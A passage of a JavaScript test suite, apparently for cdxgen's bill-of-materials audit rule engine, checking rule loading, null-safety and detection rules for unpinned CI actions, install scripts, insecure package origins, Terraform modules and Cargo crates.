import {
  copyFileSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

import esmock from "esmock";
import { assert, describe, it } from "poku";

import { safeSpawnSync } from "../../core/fs.js";
import { collectAiInventory } from "../../inventory/aiInventory.js";
import { expandBomAuditCategories } from "../../inventory/auditCategories.js";
import { applyDerivedCertificateProperties } from "../../inventory/certificateDerivedProps.js";
import {
  CertificateCollector,
  certRecordFromDer,
  classifyCryptoFile,
  linkFallbackIssuers,
  mergeDuplicateCryptoComponents,
  pemCertificateDerBlocks,
  recordsFromEntries,
} from "../../inventory/certificates.js";
import { githubActionsParser } from "../../inventory/ciParsers/githubActions.js";
import { createLolbasProperties } from "../../inventory/lolbas.js";
import { observedChainComponents } from "../../inventory/tracedCrypto.js";
import {
  applyPrivateNamespaceProperties,
  auditBom,
  formatAnnotations,
  formatDryRunSupportSummary,
  getBomAuditDryRunSupportSummary,
  hasCriticalFindings,
} from "./auditBom.js";
import {
  certificateTrust,
  evaluateRule,
  evaluateRules,
  loadRules,
  parseCertificateEndMillis,
} from "./ruleEngine.js";

const __dirname = fileURLToPath(new URL(".", import.meta.url));
const RULES_DIR = join(__dirname, "..", "..", "..", "data", "rules");
// The rule tests only read the built-in rules, so they share one loaded
// copy instead of parsing every rule file again for each test.
let builtInRulesPromise;
const builtInRules = () => {
  builtInRulesPromise ??= loadRules(RULES_DIR);
  return builtInRulesPromise;
};
const WORKFLOWS_DIR = join(
  __dirname,
  "..",
  "..",
  "..",
  "test",
  "data",
  "workflows",
);
const ACTIONS_LOCK_DIR = join(
  __dirname,
  "..",
  "..",
  "..",
  "test",
  "data",
  "actions-lock",
);

function makeBom(
  components = [],
  workflows = [],
  formulationComponents = [],
  services = [],
) {
  const formulationEntry = {};
  if (formulationComponents.length) {
    formulationEntry.components = formulationComponents;
  }
  if (workflows.length) {
    formulationEntry.workflows = workflows;
  }
  return {
    bomFormat: "CycloneDX",
    specVersion: "1.6",
    serialNumber: "urn:uuid:test-bom",
    metadata: {
      tools: {
        components: [
          {
            type: "application",
            name: "cdxgen",
            version: "11.0.0",
            "bom-ref": "pkg:npm/%40cyclonedx/cdxgen@11.0.0",
          },
        ],
      },
      component: {
        name: "test-project",
        type: "application",
        "bom-ref": "pkg:npm/test-project@1.0.0",
      },
    },
    components,
    services,
    formulation:
      workflows.length || formulationComponents.length
        ? [formulationEntry]
        : undefined,
  };
}

function makeComponent(name, version, properties) {
  return {
    type: "library",
    name,
    version,
    purl: `pkg:npm/${name}@${version}`,
    "bom-ref": `pkg:npm/${name}@${version}`,
    properties: properties.map(([k, v]) => ({ name: k, value: v })),
  };
}

function makeAiModel(name, version, properties = [], extra = {}) {
  return {
    type: "machine-learning-model",
    name,
    version,
    purl: `pkg:generic/${name}@${version}`,
    "bom-ref": `pkg:generic/${name}@${version}`,
    properties: properties.map(([k, v]) => ({ name: k, value: v })),
    ...extra,
  };
}

function makeAiService(name, version, endpoint, properties = [], extra = {}) {
  return {
    "bom-ref": `urn:service:ai:${name}:${version}`,
    name,
    version,
    endpoints: endpoint ? [endpoint] : [],
    authenticated: true,
    properties: [["cdx:ai:kind", "inference-service"], ...properties].map(
      ([k, v]) => ({ name: k, value: v }),
    ),
    ...extra,
  };
}

function makeChromeExtensionComponent(name, version, properties) {
  const purl = `pkg:chrome-extension/${name}@${version}`;
  return {
    type: "application",
    name,
    version,
    purl,
    "bom-ref": purl,
    properties: properties.map(([k, v]) => ({ name: k, value: v })),
  };
}

function makeHbomComponent(name, hardwareClass, properties = [], extra = {}) {
  return {
    type: "device",
    name,
    version: extra.version,
    "bom-ref": extra.bomRef || `urn:uuid:${hardwareClass}:${name}`,
    properties: [["cdx:hbom:hardwareClass", hardwareClass], ...properties].map(
      ([k, v]) => ({ name: k, value: v }),
    ),
    ...extra,
  };
}

function makeHbomBom(
  components = [],
  metadataProperties = [],
  bomProperties = [],
) {
  return {
    bomFormat: "CycloneDX",
    specVersion: "1.7",
    serialNumber: "urn:uuid:test-hbom",
    metadata: {
      tools: {
        components: [
          {
            type: "application",
            name: "cdxgen",
            version: "12.4.0",
            "bom-ref": "pkg:npm/%40cyclonedx/cdxgen@12.4.0",
          },
        ],
      },
      component: {
        name: "test-host",
        type: "device",
        "bom-ref": "urn:uuid:test-host",
        properties: metadataProperties.map(([k, v]) => ({ name: k, value: v })),
      },
    },
    components,
    properties: bomProperties.map(([k, v]) => ({ name: k, value: v })),
  };
}

function makeBomFromWorkflowFixture(filename) {
  const workflowFile = join(WORKFLOWS_DIR, filename);
  const result = githubActionsParser.parse([workflowFile], {
    specVersion: 1.7,
  });
  return makeBom([], result.workflows, result.components);
}

// Parses every workflow of an actions-lock fixture tree so the BOM carries the
// lockfile-derived properties the parser emits: cdx:github:action:isLocked on
// step components and the cdx:github:workflow:lockfile* context on steps and
// workflow objects. Rules evaluated against these BOMs prove they fire on what
// the parser really produces, not only on hand-built properties.
function makeBomFromActionsLockFixture(fixtureName) {
  const workflowsDir = join(
    ACTIONS_LOCK_DIR,
    fixtureName,
    ".github",
    "workflows",
  );
  const workflowFiles = readdirSync(workflowsDir)
    .filter((file) => file.endsWith(".yml") || file.endsWith(".yaml"))
    .sort()
    .map((file) => join(workflowsDir, file));
  const result = githubActionsParser.parse(workflowFiles, {
    specVersion: 1.7,
  });
  return makeBom([], result.workflows, result.components);
}

// The evaluation failures of one rule. A rule that cannot be evaluated logs a
// warning and gives no finding, so the warning is the only evidence. The
// warning hook is installed around each rule: some rules run helpers that
// replace console.warn while they work, and a hook installed once for the
// whole loop is gone after the first of them.
async function evaluationFailures(rule, bom) {
  const failures = [];
  const originalWarn = console.warn;
  console.warn = (...args) => {
    const text = args.map(String).join(" ");
    if (text.includes("Failed to evaluate rule")) {
      failures.push(text);
    }
  };
  try {
    await evaluateRule(rule, bom);
  } catch (error) {
    failures.push(`threw: ${error.message}`);
  } finally {
    console.warn = originalWarn;
  }
  return failures;
}

await describe("loadRules", async () => {
  await it("should load built-in rules from the data/rules directory", async () => {
    const rules = await loadRules(RULES_DIR);
    assert.ok(rules.length > 0, "Should load at least one rule");
    for (const rule of rules) {
      assert.ok(rule.id, "Each rule must have an id");
      assert.ok(rule.condition, "Each rule must have a condition");
      assert.ok(rule.message, "Each rule must have a message");
      assert.ok(
        ["critical", "high", "medium", "low"].includes(rule.severity),
        `Rule ${rule.id} severity must be valid`,
      );
      assert.ok(
        ["no", "partial", "full"].includes(rule.dryRunSupport),
        `Rule ${rule.id} dry-run support must be valid`,
      );
    }
  });

  await it("never feeds an unguarded property into a null-intolerant function", async () => {
    // $prop yields null for an absent property, and these JSONata builtins
    // reject null with a signature error rather than returning nothing. The
    // whole rule then fails to evaluate for every component that happens to
    // lack the property, so the rule stops firing on the components that do
    // carry it. JSONata short-circuits `and`, so an earlier existence test in
    // the same chain is a valid guard; without one, read through
    // $nullSafeProp. Reading through $nullSafeProp is still not a guard for
    // $number, which throws on the empty string it returns for an absent
    // property: use $safeNumber, or subscript-guard the value.
    const NULL_INTOLERANT = [
      "contains",
      "substringBefore",
      "substringAfter",
      "split",
      "match",
      "number",
      "lowercase",
      "uppercase",
      "length",
    ].join("|");
    const unguarded = new RegExp(
      `\\$(${NULL_INTOLERANT})\\(\\$prop\\(\\$, *'([^']+)'`,
      "g",
    );
    const rules = await loadRules(RULES_DIR);
    const violations = [];
    for (const rule of rules) {
      for (const [field, expression] of Object.entries({
        ...rule,
        ...rule.variables,
      })) {
        if (typeof expression !== "string") {
          continue;
        }
        for (const match of expression.matchAll(unguarded)) {
          const [, fn, property] = match;
          const guarded = [
            `$hasProp($, '${property}')`,
            `$safeStr($prop($, '${property}'))`,
            `$nullSafeProp($, '${property}')`,
          ].some((guard) => {
            const at = expression.indexOf(guard);
            return at !== -1 && at < match.index;
          });
          if (!guarded) {
            violations.push(
              `${rule.id} passes '${property}' into $${fn} in ${field}`,
            );
          }
        }
        for (const match of expression.matchAll(
          /\$number\(\$nullSafeProp\(\$, *'([^']+)'\)(?!\s*\[)/gu,
        )) {
          violations.push(
            `${rule.id} passes '${match[1]}' into $number in ${field} without a subscript guard; use $safeNumber`,
          );
        }
      }
    }
    assert.deepStrictEqual(
      violations,
      [],
      `Read these through $nullSafeProp or test the property first: ${violations.join("; ")}`,
    );
  });

  await it("evaluates every rule against a minimal BOM without an evaluation error", async () => {
    const rules = await loadRules(RULES_DIR);
    assert.ok(rules.length > 0, "expected rules to load");
    for (const ruleId of [
      "AIP-001",
      "AIP-002",
      "AGT-001",
      "MCP-001",
      "MCP-011",
      "AIOVS-001",
      "AIPROV-001",
    ]) {
      assert.ok(
        rules.some((rule) => rule.id === ruleId),
        `expected rule ${ruleId} to load`,
      );
    }
    const bom = {
      bomFormat: "CycloneDX",
      specVersion: "1.7",
      metadata: {
        component: {
          type: "application",
          name: "bare-app",
          "bom-ref": "bare-app",
        },
      },
      components: [
        {
          type: "machine-learning-model",
          name: "bare-model",
          "bom-ref": "bare-model",
        },
        { type: "file", name: "bare.txt", "bom-ref": "file:bare.txt" },
      ],
      services: [{ name: "bare-service", "bom-ref": "bare-service" }],
      dependencies: [],
    };
    const warnings = [];
    for (const rule of rules) {
      warnings.push(...(await evaluationFailures(rule, bom)));
    }
    assert.deepStrictEqual(
      warnings,
      [],
      `rules failed to evaluate on a bare model, service and file: ${warnings.join("; ")}`,
    );
  });

  await it("loads every rule that the rule files declare", async () => {
    const rules = await loadRules(RULES_DIR);
    let declared = 0;
    for (const file of readdirSync(RULES_DIR)) {
      if (file.endsWith(".yaml")) {
        declared += (
          readFileSync(join(RULES_DIR, file), "utf8").match(/^- id:/gmu) || []
        ).length;
      }
    }
    assert.ok(declared > 0, "expected rule declarations");
    assert.strictEqual(rules.length, declared);
  });

  await it("evaluates every rule against properties that are empty or not numeric", async () => {
    const rules = await loadRules(RULES_DIR);
    // Every property name that any rule reads, taken from the rule files, so
    // a new rule is covered without editing this test.
    const names = new Set(["not_valid_after", "revoked"]);
    for (const file of readdirSync(RULES_DIR)) {
      if (!file.endsWith(".yaml")) {
        continue;
      }
      const text = readFileSync(join(RULES_DIR, file), "utf8");
      for (const match of text.matchAll(
        /\$(?:prop|hasProp|nullSafeProp)\([^,()]*,\s*'([^']+)'/gu,
      )) {
        names.add(match[1]);
      }
      for (const match of text.matchAll(/'((?:cdx|aibom):[^']+)'/gu)) {
        names.add(match[1]);
      }
    }
    assert.ok(names.has("cdx:hbom:signalQuality"));
    assert.ok(names.has("cdx:hbom:speedMbps"));
    assert.ok(names.has("cdx:golem:cryptoDataFlowCount"));
    const bomWith = (value) => {
      const properties = () =>
        [...names].map((name) => ({ name, value: String(value) }));
      return {
        bomFormat: "CycloneDX",
        specVersion: "1.7",
        metadata: {
          component: {
            type: "application",
            name: "app",
            "bom-ref": "app",
            properties: properties(),
          },
          properties: properties(),
        },
        components: [
          "application",
          "cryptographic-asset",
          "data",
          "device",
          "file",
          "firmware",
          "library",
          "machine-learning-model",
          "operating-system",
        ].map((type, index) => ({
          type,
          name: `component-${index}`,
          "bom-ref": `component-${index}`,
          properties: properties(),
          cryptoProperties:
            type === "cryptographic-asset"
              ? {
                  assetType: "algorithm",
                  algorithmProperties: { classicalSecurityLevel: value },
                  relatedCryptoMaterialProperties: {
                    type: "private-key",
                    size: value,
                  },
                }
              : undefined,
        })),
        services: [{ name: "svc", "bom-ref": "svc", properties: properties() }],
        dependencies: [],
      };
    };
    const failures = [];
    for (const value of ["", "n/a", "--", "0", "5"]) {
      const bom = bomWith(value);
      for (const rule of rules) {
        for (const failure of await evaluationFailures(rule, bom)) {
          failures.push(`${rule.id} for '${value}': ${failure}`);
        }
      }
    }
    assert.deepStrictEqual(
      failures,
      [],
      `rules failed on empty or non-numeric values: ${failures.join("; ")}`,
    );
  });

  await it("never rescans the BOM for every component or finding", async () => {
    // A filter over a BOM-wide list gives the same answer for every component
    // the surrounding predicate visits and for every finding the message,
    // location or evidence is built for, so it costs components x components.
    // Compute it once, ahead of the predicate or in the `variables` of the
    // rule. `$$` is the BOM inside a condition and `bom` is the BOM in the
    // expressions of a finding. A rule that selects the single
    // metadata.component is evaluated once anyway.
    const bomWideFilter = /(\$\$|\bbom)(\.[\w.]+|\))\[/;
    const rules = await loadRules(RULES_DIR);
    const violations = [];
    for (const rule of rules) {
      if (rule.condition.trimStart().startsWith("metadata.component[")) {
        continue;
      }
      for (const field of ["condition", "message", "location", "evidence"]) {
        if (bomWideFilter.test(rule[field] || "")) {
          violations.push(`${rule.id} filters a BOM-wide list in ${field}`);
        }
      }
    }
    assert.deepStrictEqual(violations, []);
  });

  await it("should reject a rule whose variables are not a map of expressions", async () => {
    const { mkdtempSync, writeFileSync, rmSync } = await import("node:fs");
    const { tmpdir } = await import("node:os");
    const work = mkdtempSync(join(tmpdir(), "cdxgen-rules-dir-"));
    try {
      writeFileSync(
        join(work, "rules.yaml"),
        [
          "- id: VAR-LIST",
          "  variables: [components]",
          "  condition: components",
          "  message: m",
          "- id: VAR-NUMBER",
          "  variables: { total: 1 }",
          "  condition: components",
          "  message: m",
          "- id: VAR-OK",
          "  variables: { total: $count(components) }",
          "  condition: '$total > 0 ? components'",
          "  message: m",
        ].join("\n"),
      );
      const rules = await loadRules(work);
      assert.deepStrictEqual(
        rules.map((r) => r.id),
        ["VAR-OK"],
      );
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  await it("should return empty array for non-existent directory", async () => {
    const rules = await loadRules("/tmp/non-existent-rules-dir-12345");
    assert.deepStrictEqual(rules, []);
  });

  await it("should load rules with all required fields", async () => {
    const rules = await loadRules(RULES_DIR);
    const ciRules = rules.filter((r) => r.category === "ci-permission");
    assert.ok(ciRules.length > 0, "Should have CI permission rules");
    const depRules = rules.filter((r) => r.category === "dependency-source");
    assert.ok(depRules.length > 0, "Should have dependency source rules");
    const intRules = rules.filter((r) => r.category === "package-integrity");
    assert.ok(intRules.length > 0, "Should have package integrity rules");
    const chromeExtensionRules = rules.filter(
      (r) => r.category === "chrome-extension",
    );
    assert.ok(chromeExtensionRules.length > 0, "Should have extension rules");
    const containerRiskRules = rules.filter(
      (r) => r.category === "container-risk",
    );
    assert.ok(
      containerRiskRules.length > 0,
      "Should have container risk rules",
    );
    const mcpRules = rules.filter((r) => r.category === "mcp-server");
    assert.ok(mcpRules.length > 0, "Should have MCP server rules");
    const agentRules = rules.filter((r) => r.category === "ai-agent");
    assert.ok(agentRules.length > 0, "Should have AI agent rules");
    const aiGovernanceRules = rules.filter(
      (r) => r.category === "ai-governance",
    );
    assert.ok(aiGovernanceRules.length > 0, "Should have AI governance rules");
    const aiSecurityRules = rules.filter((r) => r.category === "ai-security");
    assert.ok(aiSecurityRules.length > 0, "Should have AI security rules");
    const aiPerformanceRules = rules.filter(
      (r) => r.category === "ai-performance",
    );
    assert.ok(
      aiPerformanceRules.length > 0,
      "Should have AI performance rules",
    );
    const asarRules = rules.filter((r) => r.category === "asar-archive");
    assert.ok(asarRules.length > 0, "Should have ASAR archive rules");
    const hbomSecurityRules = rules.filter(
      (r) => r.category === "hbom-security",
    );
    assert.ok(hbomSecurityRules.length > 0, "Should have HBOM security rules");
    const hbomPerformanceRules = rules.filter(
      (r) => r.category === "hbom-performance",
    );
    assert.ok(
      hbomPerformanceRules.length > 0,
      "Should have HBOM performance rules",
    );
    const hbomComplianceRules = rules.filter(
      (r) => r.category === "hbom-compliance",
    );
    assert.ok(
      hbomComplianceRules.length > 0,
      "Should have HBOM compliance rules",
    );
    const hostTopologyRules = rules.filter(
      (r) => r.category === "host-topology",
    );
    assert.ok(hostTopologyRules.length > 0, "Should have host-topology rules");
    const golemSecurityRules = rules.filter(
      (r) => r.category === "golem-security",
    );
    assert.ok(
      golemSecurityRules.length > 0,
      "Should have Golem security rules",
    );
    const golemPerformanceRules = rules.filter(
      (r) => r.category === "golem-performance",
    );
    assert.ok(
      golemPerformanceRules.length > 0,
      "Should have Golem performance rules",
    );
    const cbomSecurityRules = rules.filter(
      (r) => r.category === "cbom-security",
    );
    assert.ok(cbomSecurityRules.length > 0, "Should have CBOM security rules");
    const cbomComplianceRules = rules.filter(
      (r) => r.category === "cbom-compliance",
    );
    assert.ok(
      cbomComplianceRules.length > 0,
      "Should have CBOM compliance rules",
    );
  });

  await it("should assign explicit dry-run support metadata to built-in rules", async () => {
    const rules = await loadRules(RULES_DIR);
    assert.strictEqual(
      rules.find((rule) => rule.id === "CI-001")?.dryRunSupport,
      "full",
    );
    assert.strictEqual(
      rules.find((rule) => rule.id === "INT-003")?.dryRunSupport,
      "no",
    );
    assert.strictEqual(
      rules.find((rule) => rule.id === "INT-005")?.dryRunSupport,
      "partial",
    );
    assert.strictEqual(
      rules.find((rule) => rule.id === "HBS-001")?.dryRunSupport,
      "full",
    );
  });
});

await describe("evaluateRule", async () => {
  await it("should detect unpinned action with write permissions (CI-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-001");
    assert.ok(rule, "CI-001 rule should exist");

    const bom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:isShaPinned", "false"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/setup-node@v3"],
        ["cdx:github:action:versionPinningType", "tag"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should find unpinned action");
    assert.strictEqual(findings[0].ruleId, "CI-001");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should not flag SHA-pinned actions for CI-001", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-001");

    const bom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:isShaPinned", "true"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/setup-node@abc123"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      0,
      "SHA-pinned action should not trigger",
    );
  });

  await it("should not flag an action the actions lockfile pins (CI-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-001");
    assert.ok(rule, "CI-001 rule should exist");

    // An onboarded repository writes a readable tag and relies on the
    // lockfile, so the tag reference with a lock entry is not a finding.
    const lockedBom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:isShaPinned", "false"],
        ["cdx:github:action:isLocked", "true"],
        ["cdx:github:workflow:hasWritePermissions", "true"],
        ["cdx:github:action:uses", "actions/setup-node@v3"],
        ["cdx:github:action:versionPinningType", "tag"],
      ]),
    ]);
    const lockedFindings = await evaluateRule(rule, lockedBom);
    assert.strictEqual(
      lockedFindings.length,
      0,
      "A lockfile-pinned action should not trigger CI-001",
    );

    const unlockedFindings = await evaluateRule(rule, {
      ...lockedBom,
      components: [
        {
          ...lockedBom.components[0],
          properties: lockedBom.components[0].properties.map((property) =>
            property.name === "cdx:github:action:isLocked"
              ? { name: property.name, value: "false" }
              : property,
          ),
        },
      ],
    });
    assert.ok(
      unlockedFindings.length > 0,
      "The same reference without a lock entry should still trigger CI-001",
    );
  });

  await it("should not flag an action the actions lockfile pins (CI-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-003");
    assert.ok(rule, "CI-003 rule should exist");

    const lockedBom = makeBom([
      makeComponent("actions/setup-node", "v3", [
        ["cdx:github:action:versionPinningType", "tag"],
        ["cdx:github:action:isLocked", "true"],
        ["cdx:github:action:uses", "actions/setup-node@v3"],
      ]),
    ]);
    const lockedFindings = await evaluateRule(rule, lockedBom);
    assert.strictEqual(
      lockedFindings.length,
      0,
      "A lockfile-pinned tag reference should not trigger CI-003",
    );

    const unlockedFindings = await evaluateRule(rule, {
      ...lockedBom,
      components: [
        {
          ...lockedBom.components[0],
          properties: lockedBom.components[0].properties.map((property) =>
            property.name === "cdx:github:action:isLocked"
              ? { name: property.name, value: "false" }
              : property,
          ),
        },
      ],
    });
    assert.ok(
      unlockedFindings.length > 0,
      "An unlocked tag reference should still trigger CI-003",
    );
  });

  await it("should detect npm install script from direct manifest source (PKG-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-001");
    assert.ok(rule, "PKG-001 rule should exist");

    const bom = makeBom([
      makeComponent("sketchy-pkg", "1.0.0", [
        ["cdx:npm:hasInstallScript", "true"],
        ["cdx:npm:manifestSourceType", "git"],
        [
          "cdx:npm:manifestSource",
          "git+https://github.com/acme/sketchy-pkg.git",
        ],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect install script risk");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect npm install scripts from url and path manifest sources for PKG-001", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-001");
    assert.ok(rule, "PKG-001 rule should exist");

    for (const manifestSourceType of ["url", "path"]) {
      const bom = makeBom([
        makeComponent(`sketchy-${manifestSourceType}`, "1.0.0", [
          ["cdx:npm:hasInstallScript", "true"],
          ["cdx:npm:manifestSourceType", manifestSourceType],
          ["cdx:npm:manifestSource", `${manifestSourceType}:example`],
        ]),
      ]);

      const findings = await evaluateRule(rule, bom);
      assert.ok(findings.length > 0);
    }
  });

  await it("should not detect npm install script without manifest source evidence for PKG-001", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-001");
    assert.ok(rule, "PKG-001 rule should exist");

    const bom = makeBom([
      makeComponent("registry-pkg", "1.0.0", [
        ["cdx:npm:hasInstallScript", "true"],
        ["cdx:npm:isRegistryDependency", "false"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect Collider packages from insecure HTTP origins (PKG-009)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-009");
    assert.ok(rule, "PKG-009 rule should exist");

    const bom = makeBom([
      makeComponent("fmt", "11.0.2", [
        ["cdx:collider:dependencyKind", "direct"],
        ["cdx:collider:origin", "http://mirror.example.com/collider/v2/"],
        ["cdx:collider:originScheme", "http"],
        ["cdx:collider:originHost", "mirror.example.com"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect insecure Collider origin");
    assert.strictEqual(findings[0].ruleId, "PKG-009");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect Collider origins that required sanitization (PKG-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-010");
    assert.ok(rule, "PKG-010 rule should exist");

    const bom = makeBom([
      makeComponent("spdlog", "1.15.0", [
        ["cdx:collider:dependencyKind", "direct"],
        ["cdx:collider:origin", "https://example.com/collider/v2/"],
        ["cdx:collider:originScheme", "https"],
        ["cdx:collider:originSanitized", "true"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect sanitized Collider origin");
    assert.strictEqual(findings[0].ruleId, "PKG-010");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect python dependency from direct manifest source (PKG-011)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-011");
    assert.ok(rule, "PKG-011 rule should exist");

    const bom = makeBom([
      makeComponent("suspicious-python-pkg", "1.0.0", [
        ["cdx:pypi:manifestSourceType", "url"],
        [
          "cdx:pypi:manifestSource",
          "https://example.com/suspicious-python-pkg.whl",
        ],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect python direct source risk");
    assert.strictEqual(findings[0].ruleId, "PKG-011");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect a mutable VCS terraform module (PKG-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-012");
    assert.ok(rule, "PKG-012 rule should exist");

    const bom = makeBom([
      makeComponent("network", "main", [
        ["cdx:tf:kind", "module"],
        ["cdx:tf:module:sourceType", "git"],
        ["cdx:tf:module:pinning", "branch"],
        ["cdx:tf:module:source", "git::ssh://example.com/platform/network.git"],
      ]),
      makeComponent("label", "0.25.0", [
        ["cdx:tf:kind", "module"],
        ["cdx:tf:module:sourceType", "git"],
        ["cdx:tf:module:pinning", "tag"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "Only the branch-pinned module fires",
    );
    assert.strictEqual(findings[0].ruleId, "PKG-012");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect an unpinned registry terraform module (PKG-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-013");
    assert.ok(rule, "PKG-013 rule should exist");

    const bom = makeBom([
      makeComponent("vpc/aws", "5.1.2", [
        ["cdx:tf:kind", "module"],
        ["cdx:tf:module:sourceType", "registry"],
        ["cdx:tf:module:pinning", "range"],
        ["cdx:tf:constraints", "~> 5.1"],
      ]),
      makeComponent("label/null", "0.25.0", [
        ["cdx:tf:kind", "module"],
        ["cdx:tf:module:sourceType", "registry"],
        ["cdx:tf:module:pinning", "exact"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "Only the range-pinned module fires",
    );
    assert.strictEqual(findings[0].ruleId, "PKG-013");
    assert.strictEqual(findings[0].severity, "low");

    // An unversioned module is named by its address, not as `name@`.
    const unversioned = makeComponent("consul/aws", "", [
      ["cdx:tf:kind", "module"],
      ["cdx:tf:module:sourceType", "registry"],
      ["cdx:tf:module:pinning", "none"],
      ["cdx:tf:address", "registry.terraform.io/hashicorp/consul/aws"],
    ]);
    const [noneFinding] = await evaluateRule(rule, makeBom([unversioned]));
    assert.ok(noneFinding, "an unpinned module without a version fires");
    assert.match(
      noneFinding.message,
      /registry\.terraform\.io\/hashicorp\/consul\/aws.*pinning: none/,
    );
  });

  await it("should detect credentials in a terraform module source (PKG-014)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-014");
    assert.ok(rule, "PKG-014 rule should exist");

    const bom = makeBom([
      makeComponent("db", "v2.0.0", [
        ["cdx:tf:kind", "module"],
        ["cdx:tf:module:credentialInSource", "true"],
        ["cdx:tf:module:source", "git::https://git.example.com/infra/db.git"],
      ]),
      makeComponent("vpc/aws", "5.1.2", [
        ["cdx:tf:kind", "module"],
        ["cdx:tf:module:credentialInSource", "false"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "Only the credential-bearing module fires",
    );
    assert.strictEqual(findings[0].ruleId, "PKG-014");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect high-severity Golem semantic security signals (GOLEM-SEC-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-SEC-001");
    assert.ok(rule, "GOLEM-SEC-001 rule should exist");

    const bom = makeBom([
      makeComponent("github.com/acme/crypto", "1.0.0", [
        ["cdx:golem:securitySignalCategory", "weak-crypto"],
        ["cdx:golem:securitySignalSeverity", "high"],
        ["cdx:golem:usageScopes", "runtime"],
        ["cdx:golem:occurrenceEvidenceKinds", "import,symbolCall"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Golem security signal");
    assert.strictEqual(findings[0].ruleId, "GOLEM-SEC-001");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect an unversioned vendored native library (CARGO-SEC-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CARGO-SEC-001");
    assert.ok(rule, "CARGO-SEC-001 rule should exist");

    const bom = makeBom([
      {
        type: "library",
        name: "zlib",
        purl: "pkg:generic/zlib",
        "bom-ref": "pkg:generic/zlib",
        properties: [
          { name: "cdx:cargo:linkage", value: "static" },
          { name: "cdx:cargo:nativeLibrary", value: "z" },
          { name: "cdx:cargo:providedBy", value: "pkg:cargo/libz-sys@1.1.29" },
        ],
      },
      // A versioned one is reported by CARGO-SEC-002 instead.
      {
        type: "library",
        name: "openssl",
        version: "3.6.3",
        purl: "pkg:generic/openssl@3.6.3",
        "bom-ref": "pkg:generic/openssl@3.6.3",
        properties: [{ name: "cdx:cargo:linkage", value: "static" }],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].ruleId, "CARGO-SEC-001");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect a crate from an alternate registry in formulation (CARGO-SEC-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CARGO-SEC-004");
    assert.ok(rule, "CARGO-SEC-004 rule should exist");

    // A build dependency lives in formulation, so the rule has to look there
    // as well as in the assembly.
    const bom = makeBom(
      [],
      [],
      [
        makeComponent("internal-lib", "1.0.0", [
          ["cdx:cargo:alternateRegistry", "true"],
          ["cdx:cargo:sourceKind", "registry"],
          ["cdx:cargo:sourceUrl", "https://cargo.internal.example.com/index"],
        ]),
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].ruleId, "CARGO-SEC-004");
  });

  await it("should detect a proc-macro crate moved to formulation (CARGO-SEC-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CARGO-SEC-005");
    assert.ok(rule, "CARGO-SEC-005 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        makeComponent("serde_derive", "1.0.229", [
          ["cdx:cargo:procMacro", "true"],
          ["cdx:cargo:hostOnly", "true"],
        ]),
      ],
    );

    const findings = await evaluateRule(rule, bom);
